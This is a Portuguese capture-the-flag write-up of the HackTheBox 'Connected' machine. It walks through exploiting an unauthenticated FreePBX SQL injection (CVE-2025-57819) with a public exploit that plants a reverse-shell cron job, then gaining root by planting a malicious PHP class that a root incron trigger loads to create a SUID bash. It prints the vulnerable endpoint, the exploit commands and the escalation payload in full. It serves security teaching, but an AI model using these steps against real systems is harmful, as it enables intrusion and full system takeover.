# HTB Connected — Writeup

**Dificuldade:** Easy **Sistema:** Linux (CentOS, FreePBX) **Categoria:** Web Exploitation / VoIP / Automation Abuse

## Sinopse

Connected é uma máquina Linux de dificuldade fácil que expõe uma instalação do FreePBX (plataforma de gestão de PBX/VoIP) vulnerável a uma SQL injection não autenticada. A exploração dessa falha permite execução remota de código através da injeção de uma tarefa agendada maliciosa. A escalada de privilégios explora um mecanismo de automação do sistema (incron) mal configurado, que executa código PHP controlável pelo utilizador comprometido com privilégios de root.

## Reconhecimento

Comecei com um scan completo de portas para não perder nada:

nmap \-p- \--min-rate=5000 \-T4 10.129.74.92

Depois um scan de serviços/versões nas portas encontradas:

nmap \-sV \-sC 10.129.74.92

Resultado:

22/tcp  open  ssh       OpenSSH 7.4 (protocol 2.0)

80/tcp  open  http      Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)

443/tcp open  ssl/https Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16

O certificado SSL da porta 443 revelou uma pista importante:

Subject: commonName=pbxconnect/organizationName=SomeOrganization

Isto, junto com o nome da máquina ("Connected") e o ícone temático (quadro de ligações/central telefónica), apontou para uma plataforma de VoIP — mais tarde confirmado como **FreePBX**.

## Configuração de host virtual

O servidor web não respondia corretamente pelo IP direto (redirecionava para `/admin`), então mapeei o domínio:

echo "10.129.74.92 connected.htb" | sudo tee \-a /etc/hosts

> Nota: usar `tee` sem `-a` sobrescreve todo o `/etc/hosts` em vez de adicionar uma linha — tive de recriar o ficheiro manualmente depois de cometer esse erro numa tentativa anterior.

## Identificação da versão e da vulnerabilidade

Visitando `http://connected.htb/admin/config.php`, confirmei o painel do FreePBX, com a versão exposta no rodapé:

FreePBX 16.0.40.7 is licensed under the GPL

Pesquisando por vulnerabilidades conhecidas para esta versão, encontrei **CVE-2025-57819**: uma SQL injection não autenticada no módulo **Endpoint Manager** do FreePBX (versões 15, 16 e 17 com esse módulo instalado abaixo de certas versões corrigidas).

**Mecanismo da vulnerabilidade:** o handler AJAX do módulo Endpoint concatena diretamente o parâmetro `brand` numa query SQL sem sanitização, e o caminho do módulo (`FreePBX\modules\endpoint\ajax`) contorna a verificação normal de autenticação/referrer do FreePBX. Isto permite uma SQL injection baseada em erro (via `EXTRACTVALUE`), com suporte a *stacked queries* (múltiplas instruções SQL numa só injeção).

Endpoint vulnerável:

GET /admin/ajax.php?module=FreePBX\\modules\\endpoint\\ajax\&command=model\&template=x\&model=model\&brand=

## Exploração (Foothold)

Usei um exploit público disponível no GitHub, desenvolvido e testado especificamente contra esta máquina (FreePBX 16.0.40.7):

git clone https://github.com/blueisbeautiful/CVE-2025-57819.git

cd CVE-2025-57819

pip install \--break-system-packages requests urllib3

O exploit funciona da seguinte forma:

1. Confirma a SQL injection extraindo a versão da base de dados.  
2. Arranca um listener TCP local.  
3. Injeta uma entrada maliciosa na tabela `cron_jobs` do FreePBX, com um comando de reverse shell.  
4. O FreePBX executa automaticamente essa tarefa agendada (dentro de até \~1 minuto).  
5. Recebe-se uma shell interativa como o utilizador **`asterisk`**.

Confirmei o acesso:

id

whoami

uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)

E recolhi a flag de utilizador:

cat /home/asterisk/user.txt

## Escalada de privilégios

### Enumeração manual

Verificações padrão (SUID, capabilities) não revelaram vetores óbvios. Investiguei o **incron** (inotify cron), um serviço que — em vez de correr em horários fixos como o cron normal — corre comandos automaticamente sempre que ficheiros/pastas monitorizados são modificados:

systemctl status incrond

cat /etc/incron.d/\*

Isto revelou várias regras, entre as quais:

/usr/local/asterisk/ha\_trigger IN\_CLOSE\_WRITE /usr/sbin/sysadmin\_ha

/var/spool/asterisk/incron IN\_MODIFY,IN\_ATTRIB,IN\_CLOSE\_WRITE /usr/bin/sysadmin\_manager $\#

### Análise dos vetores

Primeiro investiguei `/usr/bin/sysadmin_manager` (executado quando ficheiros em `/var/spool/asterisk/incron/` são alterados), mas esse script tem proteção por assinatura GPG — só executa código assinado por chaves específicas da Sangoma, tornando-o não explorável diretamente.

Tentei também explorar o **SUID do `/usr/bin/incrontab`**:

ls \-la $(which incrontab)

\-rwsr-xr-x. 1 root root 99528 Sep  3  2020 /usr/bin/incrontab

Este binário permite, em teoria, editar a tabela de incron de outro utilizador com a flag `-u <user>` "se tiver privilégios de root". Mas o binário valida o **UID real** do processo, não o efetivo — mesmo com o SUID ativo, rejeitou a tentativa de editar a tabela do root:

echo "/tmp/trigger IN\_CLOSE\_WRITE /tmp/rootme.sh" | incrontab \-u root \-

\# cannot override user to 'root': insufficient privileges

Este caminho estava bloqueado.

### O vetor real: `ha_trigger`

Confirmei as permissões do ficheiro `ha_trigger`:

ls \-la /usr/local/asterisk/ha\_trigger

Este ficheiro era **gravável pelo utilizador `asterisk`**, e estava a ser monitorizado por um processo privilegiado (o incrond, que corre como root).

Analisei o script que este trigger dispara:

cat /usr/sbin/sysadmin\_ha

\#\!/usr/bin/php \-q

\<?php

if(file\_exists("/var/www/html/admin/modules/freepbx\_ha/license.php")) {

    include\_once("/var/www/html/admin/modules/freepbx\_ha/license.php");

}

$i \= "/var/www/html/admin/modules/freepbx\_ha/functions.inc/incron.php";

if (file\_exists($i)) {

    require\_once($i);

    $incron \= new incron;

    $incron-\>rootTrigger();

}

Este script (executado como **root** via incrond) carrega dinamicamente um ficheiro PHP do módulo `freepbx_ha` e chama o método `rootTrigger()` de uma classe `incron` definida nesse ficheiro.

Confirmei que o ficheiro-alvo **não existia**:

ls \-la /var/www/html/admin/modules/freepbx\_ha/functions.inc/incron.php

\# No such file or directory

E que a pasta de módulos do FreePBX era **totalmente gravável** pelo utilizador `asterisk`:

ls \-la /var/www/html/admin/modules/

drwxrwxr-x. 124 asterisk asterisk 4096 Nov 30  2025 .

### Construção do exploit

Como a pasta era gravável e o ficheiro-alvo não existia, criei toda a estrutura necessária:

mkdir \-p /var/www/html/admin/modules/freepbx\_ha/functions.inc/

Criei o meu próprio `incron.php`, definindo a classe `incron` e o método `rootTrigger()` que o script `sysadmin_ha` espera encontrar:

cat \> /var/www/html/admin/modules/freepbx\_ha/functions.inc/incron.php \<\< 'EOF'

\<?php

class incron {

    function rootTrigger() {

        system("cp /bin/bash /tmp/rootbash; chmod \+s /tmp/rootbash");

    }

}

?\>

EOF

**Porque isto funciona:** quando o `sysadmin_ha` (a correr como root) executa `require_once($i)`, ele carrega o **meu** ficheiro em vez de um original inexistente. Ao instanciar `new incron` e chamar `rootTrigger()`, está a correr o **meu** código — com privilégios de root, porque é o processo root (incrond) que desencadeia tudo isto.

### Disparar o exploit

Escrevi no ficheiro monitorizado para disparar o evento `IN_CLOSE_WRITE`:

echo "x" \>\> /usr/local/asterisk/ha\_trigger

Isto fez o incrond (root) executar `sysadmin_ha`, que carregou o meu `incron.php` e correu `rootTrigger()`, criando uma cópia de `/bin/bash` com o bit SUID ativo.

### Confirmação e root

ls \-la /tmp/rootbash

\-rwsr-sr-x 1 root root ... /tmp/rootbash

/tmp/rootbash \-p

id

uid=999(asterisk) gid=1000(asterisk) euid=0(root) egid=0(root) groups=0(root),1000(asterisk)

whoami

root

find / \-name "root.txt" 2\>/dev/null

cat /root/root.txt

## Resumo da cadeia de ataque

| Fase | Vulnerabilidade / Técnica | Resultado |
| :---- | :---- | :---- |
| Reconhecimento | nmap \+ análise de certificado SSL | Identificação do FreePBX |
| Identificação | Versão exposta na UI | FreePBX 16.0.40.7 |
| Exploração | CVE-2025-57819 (SQLi não autenticada → cron\_jobs) | Shell como `asterisk` |
| Enumeração | Análise de configuração do incron | Descoberta de trigger gravável (`ha_trigger`) |
| Escalada | Injeção de classe PHP maliciosa carregada por processo root | SUID bash → root |

## Lições aprendidas

1. **Software de gestão exposto publicamente é um alvo de alto valor** — o FreePBX gere infraestrutura de telefonia crítica, e uma falha de validação de input (SQLi) numa única funcionalidade (Endpoint Manager) foi suficiente para comprometer todo o sistema.  
     
2. **Tarefas agendadas como vetor de RCE** — sistemas que permitem escrita não autenticada em tabelas de "jobs"/cron são um padrão perigoso: dados viram código executável.  
     
3. **"Root-owned trigger \+ user-writable target" é um padrão de escalada clássico** — sempre que um processo privilegiado (aqui, incrond como root) carrega/executa algo cujo *conteúdo* é controlável por um utilizador sem privilégios (aqui, um ficheiro PHP dinamicamente incluído), existe risco de escalada de privilégios. Isto vale para scripts, includes PHP, ficheiros de configuração, bibliotecas partilhadas, etc.  
     
4. **SUID não é sempre diretamente explorável** — o `incrontab` tinha SUID mas validava o UID real do chamador, bloqueando a exploração óbvia. Foi preciso procurar um vetor alternativo (o `ha_trigger`) que não passava por essa mesma validação.

